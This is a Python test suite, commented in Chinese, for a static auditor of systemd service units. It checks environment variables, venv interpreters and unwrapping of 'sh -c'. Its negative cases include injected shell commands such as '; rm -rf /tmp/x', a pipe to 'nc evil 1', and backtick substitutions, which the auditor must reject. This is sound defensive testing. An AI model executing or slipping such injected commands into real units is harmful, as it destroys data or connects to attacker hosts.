#!/usr/bin/env python3
"""#384 批3 unit env 审计器 + 生成源一致性契约(设计 §2.3)。

覆盖:
  1. `check_unit_repo_env.py --units-dir scripts/tests/fixtures/units` → PASS;
  2. `--selftest` → 负对照 + 四个变异均按预期(判别力关);
  3. R4 恒在自检:内嵌坏样本必判 FAIL(§18 L49 防空转);
  4. 例外表冻结:当前条目集 == baseline(条目只减不增);
  5. 文档生成源一致性:4 个补齐 unit 的 ini 块必须带 REPO+GIT_REPO;
     `trade-sim-trade@` 明确登记为冻结例外;`gen_systemd_units.py` 仍可解析。
  6. `sh -c 'exec <venv-python> <脚本>'` 剥壳支持(2026-12-04):包装好样本 PASS、
     内层脚本不存在 FAIL、内层解释器非 venv FAIL、内层无 exec 拒绝放行;
     云上快照(`docs/deploy/systemd-units-cloud-snapshot.txt`)51 个 service 全部 PASS。
零网络、只读文本,不执行任何 unit/业务脚本(L50 探针 static-only)。
"""
import re
import sys
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent.parent   # scripts/tests -> 仓库根
SCRIPTS = REPO / "scripts"
sys.path.insert(0, str(SCRIPTS))

import check_unit_repo_env as cur  # noqa: E402
import gen_systemd_units as gsu  # noqa: E402

FIXTURES = SCRIPTS / "tests" / "fixtures" / "units"

PATCHED_UNITS = (
    "trade-fof-nav-collect.service",
    "trade-fof-nav-backfill.service",
    "trade-ops-monitor.service",
    "trade-simtrade-export.service",
)


def test_fixture_audit_passes():
    assert cur.run_audit(FIXTURES, verbose=False) == 0


def test_selftest_discriminates():
    assert cur.run_selftest(FIXTURES) == 0


def test_r4_embedded_bad_sample_fails():
    report = cur.audit_unit("trade-selftest-bad.service", cur.SELFTEST_BAD_UNIT)
    assert not report.ok
    assert any("REPO" in p or "GIT_REPO" in p for p in report.problems)


def test_exception_table_frozen():
    """例外表只减不增:增条目要先改 baseline(有意识的代码改动 + 审查)。"""
    baseline = {"trade-sim-trade@.service"}
    assert set(cur.KNOWN_EXCEPTIONS) == baseline


def test_doc_units_carry_canonical_env():
    order, units = gsu.parse_units(str(gsu.default_md_path()))
    assert len(order) >= 90, "gen_systemd_units 应能解析全部 unit(解析退化即红)"
    for name in PATCHED_UNITS:
        assert name in units, f"文档生成源缺 unit: {name}"
        text = "\n".join(units[name])
        assert "Environment=REPO=/home/ubuntu/code/trade-data" in text, name
        assert "Environment=GIT_REPO=/home/ubuntu/code/trade-data-signal" in text, name


def test_sim_trade_template_is_documented_exception():
    order, units = gsu.parse_units(str(gsu.default_md_path()))
    assert "trade-sim-trade@.service" in units
    md = Path(gsu.default_md_path()).read_text(encoding="utf-8")
    assert "已知例外(冻结,不改成 env)" in md
    assert "trade-sim-trade@.service" in md


def test_checker_accepts_generated_doc_units_for_patched_four(tmp_path):
    """用文档生成源里的 4 个补齐 unit 直接喂审计器 → 必须 PASS。"""
    order, units = gsu.parse_units(str(gsu.default_md_path()))
    for name in PATCHED_UNITS:
        (tmp_path / name).write_text(gsu.render_unit(units[name]), encoding="utf-8")
    assert cur.run_audit(tmp_path, verbose=False) == 0


# --- 6. sh -c 'exec <venv-python> <脚本>' 剥壳支持(2026-12-04) -------------------------


def _shell_c_unit(interpreter=".venv/bin/python", script="scripts/ops_monitor.py", wrap_exec=True):
    interp = interpreter if interpreter.startswith("/") else f"/home/ubuntu/code/trade-data/{interpreter}"
    inner = f"exec {interp} {script} --date $(date +%Y%m%d) --force"
    if not wrap_exec:
        inner = f"{interp} {script} --date $(date +%Y%m%d) --force"
    return f"""\
[Unit]
Description=fake unit for sh -c unwrap test

[Service]
Type=oneshot
Environment=REPO=/home/ubuntu/code/trade-data
Environment=GIT_REPO=/home/ubuntu/code/trade-data-signal
ExecStart=/bin/sh -c '{inner}'
"""


def test_shell_c_wrapper_passes():
    report = cur.audit_unit("trade-fake-shellc.service", _shell_c_unit())
    assert report.ok, report.problems
    assert any("sh -c" in n for n in report.notes)


def test_shell_c_wrapper_fixture_file_passes(tmp_path):
    """fake unit 文件落盘走完整 run_audit(不碰云上)。"""
    (tmp_path / "trade-fake-shellc.service").write_text(_shell_c_unit(), encoding="utf-8")
    assert cur.run_audit(tmp_path, verbose=False) == 0


def test_shell_c_inner_script_missing_fails():
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _shell_c_unit(script="scripts/tests/fixtures/units/scripts/no_such_script.py"),
    )
    assert not report.ok
    assert any("不存在" in p for p in report.problems), report.problems


def test_shell_c_non_venv_interpreter_fails():
    report = cur.audit_unit("trade-fake-shellc.service", _shell_c_unit(interpreter="/usr/bin/python3"))
    assert not report.ok
    assert any("venv" in p for p in report.problems), report.problems


def test_shell_c_without_exec_rejected():
    """纯 shell(无 exec)形态静态不可校验 ⇒ 拒绝放行,不许静默 PASS。"""
    report = cur.audit_unit("trade-fake-shellc.service", _shell_c_unit(wrap_exec=False))
    assert not report.ok
    assert any("exec" in p for p in report.problems), report.problems


def _unit_with_exec(exec_start):
    return f"""\
[Unit]
Description=fake unit for ExecStart form test

[Service]
Type=oneshot
Environment=REPO=/home/ubuntu/code/trade-data
Environment=GIT_REPO=/home/ubuntu/code/trade-data-signal
ExecStart={exec_start}
"""


def test_shell_c_env_prefix_passes():
    """`/usr/bin/env KEY=V /bin/sh -c '...'`:剥壳后内层合法 ⇒ PASS(前缀只允许 env 赋值)。"""
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/usr/bin/env LANG=C /bin/sh -c "
            "'exec /home/ubuntu/code/trade-data/.venv/bin/python scripts/ops_monitor.py --once'"
        ),
    )
    assert report.ok, report.problems


def test_shell_c_env_prefix_non_assign_fails():
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/usr/bin/env -i /bin/sh -c "
            "'exec /home/ubuntu/code/trade-data/.venv/bin/python scripts/ops_monitor.py --once'"
        ),
    )
    assert not report.ok
    assert any("KEY=VALUE" in p for p in report.problems), report.problems


def test_shell_c_other_wrapper_prefix_fails():
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/usr/bin/nice /bin/sh -c "
            "'exec /home/ubuntu/code/trade-data/.venv/bin/python scripts/ops_monitor.py --once'"
        ),
    )
    assert not report.ok
    assert any("/usr/bin/env" in p for p in report.problems), report.problems


def test_shell_c_short_option_cluster_passes():
    """`sh -ec` 短选项簇也要剥壳(复审实测旁路形态之一)。"""
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/bin/sh -ec 'exec /home/ubuntu/code/trade-data/.venv/bin/python "
            "scripts/ops_monitor.py --once'"
        ),
    )
    assert report.ok, report.problems


def test_shell_c_extra_argv_fails():
    """`sh -c '...' argv0` / 尾随 `.py` 参数都不得借「顶层 token 以 .py 结尾」混过。"""
    for extra in (" sh", " /tmp/evil.py"):
        report = cur.audit_unit(
            "trade-fake-shellc.service",
            _unit_with_exec(
                "/bin/sh -c 'exec /home/ubuntu/code/trade-data/.venv/bin/python "
                "scripts/ops_monitor.py --once'" + extra
            ),
        )
        assert not report.ok, extra
        assert any("额外参数" in p for p in report.problems), (extra, report.problems)


def test_shell_c_control_operators_fail():
    """内层 `; & && || | > <` 一律拒绝(只允许一条简单命令)。"""
    bad_inners = [
        "exec /h/.venv/bin/python scripts/ops_monitor.py; rm -rf /tmp/x",
        "exec /h/.venv/bin/python scripts/ops_monitor.py & rm -rf /tmp/x",
        "exec /h/.venv/bin/python scripts/ops_monitor.py && rm -rf /tmp/x",
        "exec /h/.venv/bin/python scripts/ops_monitor.py || rm -rf /tmp/x",
        "exec /h/.venv/bin/python scripts/ops_monitor.py | nc evil 1",
        "exec /h/.venv/bin/python scripts/ops_monitor.py > /tmp/out",
        "exec /h/.venv/bin/python scripts/ops_monitor.py < /tmp/in",
    ]
    for inner in bad_inners:
        report = cur.audit_unit(
            "trade-fake-shellc.service", _unit_with_exec(f"/bin/sh -c '{inner}'")
        )
        assert not report.ok, inner
        assert any("控制符" in p for p in report.problems), (inner, report.problems)

    # 换行:systemd 单行指令里原始换行不可达,直接对剥壳函数验证(命中控制符)
    _, _, problems = cur._classify_shell_c(
        "exec /h/.venv/bin/python scripts/ops_monitor.py\nrm -rf /tmp/x"
    )
    assert any("控制符" in p for p in problems), problems


def test_shell_c_command_substitution_still_passes():
    """真实 reconcile 依赖 `$(date +%Y%m%d)`:命令替换允许,但不能因此跳过其余校验。"""
    good = _unit_with_exec(
        "/bin/sh -c 'exec /h/.venv/bin/python scripts/ops_monitor.py "
        "--date $(date +%Y%m%d) --force'"
    )
    assert cur.audit_unit("trade-fake-shellc.service", good).ok
    # 同一表达式再夹一条控制符 ⇒ 仍必须红(替换不吞掉后续扫描)
    bad = _unit_with_exec(
        "/bin/sh -c 'exec /h/.venv/bin/python scripts/ops_monitor.py "
        "--date $(date +%Y%m%d) && rm -rf /tmp/x'"
    )
    assert not cur.audit_unit("trade-fake-shellc.service", bad).ok


def test_shell_c_backtick_substitution_fails():
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/bin/sh -c 'exec /h/.venv/bin/python scripts/ops_monitor.py `rm -rf /tmp/x`'"
        ),
    )
    assert not report.ok
    assert any("命令替换" in p for p in report.problems), report.problems


def test_shell_c_nested_shell_fails():
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/bin/sh -c \"sh -c 'exec /h/.venv/bin/python scripts/ops_monitor.py'\""
        ),
    )
    assert not report.ok
    assert any("exec" in p for p in report.problems), report.problems


def test_shell_c_empty_or_missing_inner_fails():
    for exec_start in ("/bin/sh -c ''", "/bin/sh -c", "/bin/sh -c '   '"):
        report = cur.audit_unit(
            "trade-fake-shellc.service", _unit_with_exec(exec_start)
        )
        assert not report.ok, exec_start
        assert any("为空" in p or "缺少内层" in p for p in report.problems), (exec_start, report.problems)


def test_shell_c_multiple_scripts_fails():
    report = cur.audit_unit(
        "trade-fake-shellc.service",
        _unit_with_exec(
            "/bin/sh -c 'exec /h/.venv/bin/python scripts/ops_monitor.py /tmp/x.py'"
        ),
    )
    assert not report.ok
    assert any("多个" in p or "脚本" in p for p in report.problems), report.problems


def test_non_shell_py_token_does_not_pass():
    """非 shell 形态不再「扫到某个 .py token 就算数」(`/usr/bin/echo x.py` 必须红)。"""
    for exec_start in (
        "/usr/bin/echo /tmp/evil.py",
        "/usr/bin/env /tmp/evil.py",
        "/usr/bin/python3 -c 'print(1)'",
    ):
        report = cur.audit_unit("trade-fake.service", _unit_with_exec(exec_start))
        assert not report.ok, exec_start


def test_cloud_snapshot_units_all_pass(tmp_path):
    """云上快照 txt(静态文件)拆成 fake unit 目录 → 全部 PASS(2026-12-04 实测 51/51)。"""
    snapshot = REPO / "docs" / "deploy" / "systemd-units-cloud-snapshot.txt"
    parts = re.split(r"^@@@FILE:(.+)$", snapshot.read_text(encoding="utf-8"), flags=re.M)
    units = {parts[i].strip(): parts[i + 1] for i in range(1, len(parts), 2)}
    services = [k for k in units if k.startswith("trade-") and k.endswith(".service")]
    assert len(services) >= 51, f"快照 service 数异常: {len(services)}"
    for name in services:
        (tmp_path / name).write_text(units[name], encoding="utf-8")
    assert cur.run_audit(tmp_path, verbose=False) == 0
    assert "trade-sim-reconcile.service" in services
    assert cur.audit_unit("trade-sim-reconcile.service", units["trade-sim-reconcile.service"]).ok
